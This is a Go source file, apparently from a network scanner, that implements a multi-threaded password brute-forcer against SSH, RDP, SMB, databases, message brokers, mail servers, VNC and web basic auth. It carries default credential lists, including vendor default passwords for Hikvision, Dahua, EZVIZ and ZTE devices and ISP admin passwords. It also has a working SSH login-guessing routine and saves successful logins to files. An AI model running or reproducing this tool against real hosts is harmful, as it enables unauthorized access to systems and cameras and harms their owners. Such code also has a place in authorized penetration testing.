package main

import (
	"encoding/json"
	"fmt"
	"net"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"golang.org/x/crypto/ssh"
)

type BruteHit struct {
	Host     string `json:"host"`
	Port     int    `json:"port"`
	Service  string `json:"service"`
	Username string `json:"username"`
	Password string `json:"password"`
	Detail   string `json:"detail,omitempty"`
}

type bruteTask struct {
	r   Result
	svc string
}

type attemptStatus int

const (
	attemptFail attemptStatus = iota
	attemptSuccess
	attemptNetErr
)

type Cred struct {
	User string
	Pass string
}

var defaultBruteUsers = []string{
	"root", "admin", "administrator", "user", "guest", "ubuntu", "pi", "support", "default", "test",
	"postgres", "mysql", "anonymous",
}

// thu tu uu tien: pass pho bien nhat truoc de -bmax khong cat mat co hoi.
var defaultBrutePasses = []string{
	"", "admin", "123456", "password", "12345", "1234", "admin123", "root", "toor",
	"888888", "666666", "public", "private", "P@ssw0rd", "Admin@123", "admin@123",
	"password123", "12345678", "123456789", "guest", "ubuntu", "pi", "test",
	"000000", "111111", "123123", "qwerty", "letmein", "welcome", "changeme",
	"default", "ezviz", "hikvision", "dahua", "88888888", "1234567890",
}

func normalizeBruteSvc(s string) string {
	s = strings.ToLower(strings.TrimSpace(s))
	switch s {
	case "postgresql":
		return "postgres"
	case "smtps":
		return "smtp"
	case "pop3s":
		return "pop3"
	case "imaps":
		return "imap"
	case "ldaps":
		return "ldap"
	case "rabbitmq-mgmt", "rabbitmq-mgmt-tls", "rabbitmq_mgmt":
		return "rabbitmq"
	case "cql":
		return "cassandra"
	case "amq", "activemq-web", "activemq_web":
		return "activemq"
	case "es", "elastic":
		return "elasticsearch"
	}
	return s
}

func bruteServiceFor(r Result) string {
	svc := normalizeBruteSvc(r.Service)
	switch svc {
	case "ssh", "redis", "smb", "mysql", "postgres", "mssql", "mongodb", "ldap",
		"smtp", "pop3", "imap", "snmp", "mqtt", "kafka", "cassandra", "rabbitmq",
		"activemq", "elasticsearch", "rdp",
		"ftp", "telnet", "vnc", "web":
		if svc == "web" {
			if r.HTTP != nil && strings.Contains(strings.ToLower(r.HTTP.Auth), "basic") {
				return "web"
			}
			return ""
		}
		return svc
	}
	switch r.Port {
	case 8161:
		return "activemq"
	case 9200:
		return "elasticsearch"
	case 15672, 15671:
		return "rabbitmq"
	}
	if r.HTTP != nil && strings.Contains(strings.ToLower(r.HTTP.Auth), "basic") {
		return "web"
	}
	switch r.Port {
	case 22:
		return "ssh"
	case 6379:
		return "redis"
	case 445:
		return "smb"
	case 3306:
		return "mysql"
	case 5432:
		return "postgres"
	case 1433:
		return "mssql"
	case 27017:
		return "mongodb"
	case 389, 636, 3268, 3269:
		return "ldap"
	case 25, 465, 587:
		return "smtp"
	case 110, 995:
		return "pop3"
	case 143, 993:
		return "imap"
	case 161:
		return "snmp"
	case 1883:
		return "mqtt"
	case 9092:
		return "kafka"
	case 9042:
		return "cassandra"
	case 15672, 15671:
		return "rabbitmq"
	case 3389:
		return "rdp"
	case 8161:
		return "activemq"
	case 9200:
		return "elasticsearch"
	case 21:
		return "ftp"
	case 23:
		return "telnet"
	case 5900:
		return "vnc"
	}
	return ""
}

func deviceCreds(device string) []Cred {
	ld := strings.ToLower(device)
	var out []Cred
	add := func(u, p string) { out = append(out, Cred{User: u, Pass: p}) }
	switch {
	case strings.Contains(ld, "ezviz"):
		add("admin", "")
		add("admin", "admin")
		add("admin", "12345")
		add("admin", "123456")
		add("admin", "ezviz")
		add("admin", "admin123")
		add("admin", "Hik12345")
		add("admin", "EZVIZ2015")
		add("admin", "admin888")
	case strings.Contains(ld, "hikvision"):
		add("admin", "12345")
		add("admin", "admin")
		add("admin", "")
		add("admin", "Admin123")
		add("admin", "hik12345")
		add("root", "12345")
		add("root", "root")
	case strings.Contains(ld, "dahua"):
		add("admin", "admin")
		add("admin", "")
		add("admin", "123456")
		add("admin", "888888")
		add("888888", "888888")
		add("666666", "666666")
	case strings.Contains(ld, "zte"):
		add("admin", "admin")
		add("admin", "")
		add("admin", "12345")
		add("admin", "password")
		add("user", "user")
		add("telecomadmin", "nE7jA%5m")
		add("CMCCAdmin", "aDm8H%MdA")
	case strings.Contains(ld, "mxchip"):
		add("admin", "admin")
		add("admin", "")
		add("admin", "123456")
		add("admin", "888888")
		add("root", "admin")
	}
	return out
}

// buildCreds: creds rieng cho tung service + device-aware + pass-major ordering.
func buildCreds(svc string, r Result, users, passes []string, max int) []Cred {
	seen := map[string]bool{}
	var out []Cred
	add := func(u, p string) {
		k := u + "\x00" + p
		if seen[k] {
			return
		}
		seen[k] = true
		out = append(out, Cred{User: u, Pass: p})
	}
	if svc == "vnc" || svc == "snmp" {
		// chi dung password/community, user bi bo qua
		for _, p := range passes {
			add("", p)
		}
	} else {
		for _, c := range deviceCreds(r.Device) {
			add(c.User, c.Pass)
		}
		for _, p := range passes {
			for _, u := range users {
				add(u, p)
			}
		}
	}
	if max > 0 && len(out) > max {
		out = out[:max]
	}
	return out
}

func loadCredList(spec string, defaults []string) []string {
	spec = strings.TrimSpace(spec)
	if spec == "" {
		return defaults
	}
	if st, err := os.Stat(spec); err == nil && !st.IsDir() {
		if lines, err := readLines(spec); err == nil {
			return lines
		}
	}
	var out []string
	for _, p := range strings.Split(spec, ",") {
		out = append(out, strings.TrimSpace(p))
	}
	return out
}

func runBrute(cfg *Config, results []Result, outdir string) []BruteHit {
	allowed := map[string]bool{}
	for _, s := range splitSpecs(cfg.BruteServices) {
		s = normalizeBruteSvc(s)
		if s == "all" {
			allowed["all"] = true
			continue
		}
		if s != "" {
			allowed[s] = true
		}
	}

	logf := func(format string, args ...any) {
		if !cfg.Silent {
			fmt.Printf("%s "+format+"\n", append([]any{cyan(cfg, "[*]")}, args...)...)
		}
	}

	var tasks []bruteTask
	for _, r := range results {
		svc := bruteServiceFor(r)
		if svc == "" || (!allowed["all"] && !allowed[svc]) {
			continue
		}
		tasks = append(tasks, bruteTask{r: r, svc: svc})
	}
	if len(tasks) == 0 {
		logf("brute: khong co service nao phu hop")
		return nil
	}

	users := loadCredList(cfg.BruteUsers, defaultBruteUsers)
	passes := loadCredList(cfg.BrutePasses, defaultBrutePasses)

	// precheck: service khong dat mat khau (redis/vnc/mongodb)
	var active []bruteTask
	var hits []BruteHit
	var mu sync.Mutex
	for _, t := range tasks {
		if ok, detail := brutePrecheck(cfg, t.svc, t.r.Host, t.r.Port); ok {
			h := BruteHit{Host: t.r.Host, Port: t.r.Port, Service: t.svc, Detail: detail}
			hits = append(hits, h)
			if !cfg.Silent {
				fmt.Printf("%s %s %s:%d no-auth (%s)\n", yellow(cfg, "[!]"), t.svc, t.r.Host, t.r.Port, detail)
			}
			continue
		}
		active = append(active, t)
	}

	taskCreds := make([][]Cred, len(active))
	maxCreds := 0
	for i, t := range active {
		cs := buildCreds(t.svc, t.r, users, passes, cfg.BruteMax)
		taskCreds[i] = cs
		if len(cs) > maxCreds {
			maxCreds = len(cs)
		}
	}
	logf("brute: %d service | creds toi da %d/service (users=%d passes=%d cap=%d) threads=%d rate=%d timeout=%s",
		len(tasks), maxCreds, len(users), len(passes), cfg.BruteMax, cfg.BruteThreads, cfg.BruteRate, cfg.BruteTimeout)
	if len(active) == 0 || maxCreds == 0 {
		return writeBruteHits(cfg, outdir, hits)
	}

	type taskState struct {
		done    atomic.Bool
		dead    atomic.Bool
		netErrs atomic.Int32
	}
	states := make([]taskState, len(active))

	type bruteJob struct {
		taskIdx int
		cred    Cred
	}
	jobs := make(chan bruteJob, 256)

	var limiter <-chan time.Time
	if cfg.BruteRate > 0 {
		interval := time.Second / time.Duration(cfg.BruteRate)
		if interval < time.Nanosecond {
			interval = time.Nanosecond
		}
		tk := time.NewTicker(interval)
		defer tk.Stop()
		limiter = tk.C
	}

	workers := cfg.BruteThreads
	if workers < 1 {
		workers = 1
	}
	var wg sync.WaitGroup
	for i := 0; i < workers; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for j := range jobs {
				st := &states[j.taskIdx]
				if st.done.Load() || st.dead.Load() {
					continue
				}
				if limiter != nil {
					<-limiter
				}
				t := active[j.taskIdx]
				status, detail := bruteAttemptTask(cfg, t.r, t.svc, j.cred, cfg.BruteTimeout)
				switch status {
				case attemptSuccess:
					if st.done.CompareAndSwap(false, true) {
						h := BruteHit{
							Host: t.r.Host, Port: t.r.Port, Service: t.svc,
							Username: j.cred.User, Password: j.cred.Pass, Detail: detail,
						}
						mu.Lock()
						hits = append(hits, h)
						mu.Unlock()
						if !cfg.Silent {
							fmt.Printf("%s HIT %s %s:%d %s:%s (%s)\n",
								red(cfg, "[!]"), t.svc, t.r.Host, t.r.Port, j.cred.User, j.cred.Pass, detail)
						}
					}
				case attemptNetErr:
					if st.netErrs.Add(1) >= 3 {
						if st.dead.CompareAndSwap(false, true) && !cfg.Silent {
							fmt.Printf("%s brute %s %s:%d dung do loi ket noi\n", dim(cfg, "[*]"), t.svc, t.r.Host, t.r.Port)
						}
					}
					time.Sleep(150 * time.Millisecond)
				default:
					st.netErrs.Store(0)
				}
			}
		}()
	}

	for ti, t := range active {
		if !cfg.Silent {
			fmt.Printf("%s brute %s %s:%d ...\n", dim(cfg, "[*]"), t.svc, t.r.Host, t.r.Port)
		}
		for _, c := range taskCreds[ti] {
			jobs <- bruteJob{taskIdx: ti, cred: c}
		}
	}
	close(jobs)
	wg.Wait()

	sort.Slice(hits, func(i, j int) bool {
		if hits[i].Host != hits[j].Host {
			return ipLess(hits[i].Host, hits[j].Host)
		}
		if hits[i].Port != hits[j].Port {
			return hits[i].Port < hits[j].Port
		}
		return hits[i].Username < hits[j].Username
	})
	return writeBruteHits(cfg, outdir, hits)
}

func writeBruteHits(cfg *Config, outdir string, hits []BruteHit) []BruteHit {
	if outdir == "" {
		return hits
	}
	if len(hits) == 0 {
		_ = os.WriteFile(filepath.Join(outdir, "brute_hits.txt"), []byte("khong co credential thanh cong\n"), 0644)
		if !cfg.Silent {
			fmt.Printf("%s brute xong: 0 hit\n", cyan(cfg, "[*]"))
		}
		return hits
	}
	var sb strings.Builder
	nf, err := os.Create(filepath.Join(outdir, "brute_hits.ndjson"))
	if err == nil {
		defer nf.Close()
	}
	enc := json.NewEncoder(nf)
	for _, h := range hits {
		line := fmt.Sprintf("%s %s:%d user=%q pass=%q %s\n", h.Service, h.Host, h.Port, h.Username, h.Password, h.Detail)
		sb.WriteString(line)
		if nf != nil {
			_ = enc.Encode(h)
		}
	}
	_ = os.WriteFile(filepath.Join(outdir, "brute_hits.txt"), []byte(sb.String()), 0644)
	if !cfg.Silent {
		fmt.Printf("%s brute xong: %d hit -> %s\n", cyan(cfg, "[*]"), len(hits), filepath.Join(outdir, "brute_hits.txt"))
	}
	return hits
}

func bruteAttemptTask(cfg *Config, r Result, svc string, cred Cred, timeout time.Duration) (attemptStatus, string) {
	if svc == "web" {
		base := ""
		if r.HTTP != nil {
			base = r.HTTP.URL
		}
		if base == "" {
			base = fmt.Sprintf("http://%s:%d/", r.Host, r.Port)
		}
		return webAttemptURL(base, cred.User, cred.Pass, timeout)
	}
	return bruteAttempt(cfg, svc, r.Host, r.Port, cred.User, cred.Pass, timeout)
}

func bruteAttempt(cfg *Config, svc, host string, port int, user, pass string, timeout time.Duration) (attemptStatus, string) {
	switch svc {
	case "ssh":
		return sshAttempt(host, port, user, pass, timeout)
	case "redis":
		return redisAttempt(host, port, user, pass, timeout)
	case "ftp":
		return ftpAttempt(host, port, user, pass, timeout)
	case "telnet":
		return telnetAttempt(host, port, user, pass, timeout)
	case "vnc":
		return vncAttempt(host, port, pass, timeout)
	case "mysql":
		return mysqlAttempt(host, port, user, pass, timeout)
	case "postgres":
		return postgresAttempt(host, port, user, pass, timeout)
	case "mssql":
		return mssqlAttempt(host, port, user, pass, timeout)
	case "mongodb":
		return mongoAttempt(host, port, user, pass, timeout)
	case "ldap":
		return ldapAttempt(host, port, user, pass, timeout)
	case "smtp":
		return smtpAttempt(host, port, user, pass, timeout)
	case "pop3":
		return pop3Attempt(host, port, user, pass, timeout)
	case "imap":
		return imapAttempt(host, port, user, pass, timeout)
	case "snmp":
		return snmpAttempt(host, port, pass, timeout)
	case "smb":
		return smbAttempt(host, port, user, pass, timeout)
	case "mqtt":
		return mqttAttempt(host, port, user, pass, timeout)
	case "kafka":
		return kafkaAttempt(host, port, user, pass, timeout)
	case "cassandra":
		return cassandraAttempt(host, port, user, pass, timeout)
	case "rabbitmq":
		return rabbitAttempt(host, port, user, pass, timeout)
	case "activemq":
		return activemqAttempt(host, port, user, pass, timeout)
	case "elasticsearch":
		return elasticsearchAttempt(host, port, user, pass, timeout)
	case "rdp":
		return rdpAttempt(host, port, user, pass, timeout)
	}
	return attemptFail, "unsupported"
}

func brutePrecheck(cfg *Config, svc, host string, port int) (bool, string) {
	switch svc {
	case "redis":
		ok, detail, _ := redisNoAuth(host, port, cfg.BruteTimeout)
		return ok, detail
	case "vnc":
		ok, detail, _ := vncNoAuth(host, port, cfg.BruteTimeout)
		return ok, detail
	case "mongodb":
		ok, detail, _ := mongoNoAuth(host, port, cfg.BruteTimeout)
		return ok, detail
	case "mqtt":
		ok, detail, _ := mqttNoAuth(host, port, cfg.BruteTimeout)
		return ok, detail
	case "kafka":
		ok, detail, _ := kafkaNoAuth(host, port, cfg.BruteTimeout)
		return ok, detail
	case "cassandra":
		ok, detail, _ := cassandraNoAuth(host, port, cfg.BruteTimeout)
		return ok, detail
	case "rabbitmq":
		ok, detail, _ := rabbitNoAuth(host, port, cfg.BruteTimeout)
		return ok, detail
	case "activemq":
		ok, detail, _ := activemqNoAuth(host, port, cfg.BruteTimeout)
		return ok, detail
	case "elasticsearch":
		ok, detail, _ := elasticsearchNoAuth(host, port, cfg.BruteTimeout)
		return ok, detail
	}
	return false, ""
}

func sshAttempt(host string, port int, user, pass string, timeout time.Duration) (attemptStatus, string) {
	addr := net.JoinHostPort(host, strconv.Itoa(port))
	conn, err := net.DialTimeout("tcp", addr, timeout)
	if err != nil {
		return attemptNetErr, err.Error()
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(timeout + 2*time.Second))
	sc := &ssh.ClientConfig{
		User:            user,
		Auth:            []ssh.AuthMethod{ssh.Password(pass)},
		HostKeyCallback: ssh.InsecureIgnoreHostKey(),
		Timeout:         timeout,
	}
	cc, chans, reqs, err := ssh.NewClientConn(conn, addr, sc)
	if err != nil {
		es := strings.ToLower(err.Error())
		if strings.Contains(es, "unable to authenticate") ||
			strings.Contains(es, "no supported methods remain") ||
			strings.Contains(es, "authentication failed") {
			return attemptFail, ""
		}
		if strings.Contains(es, "handshake failed") {
			return attemptFail, err.Error()
		}
		return attemptNetErr, err.Error()
	}
	ssh.NewClient(cc, chans, reqs).Close()
	return attemptSuccess, "password accepted"
}
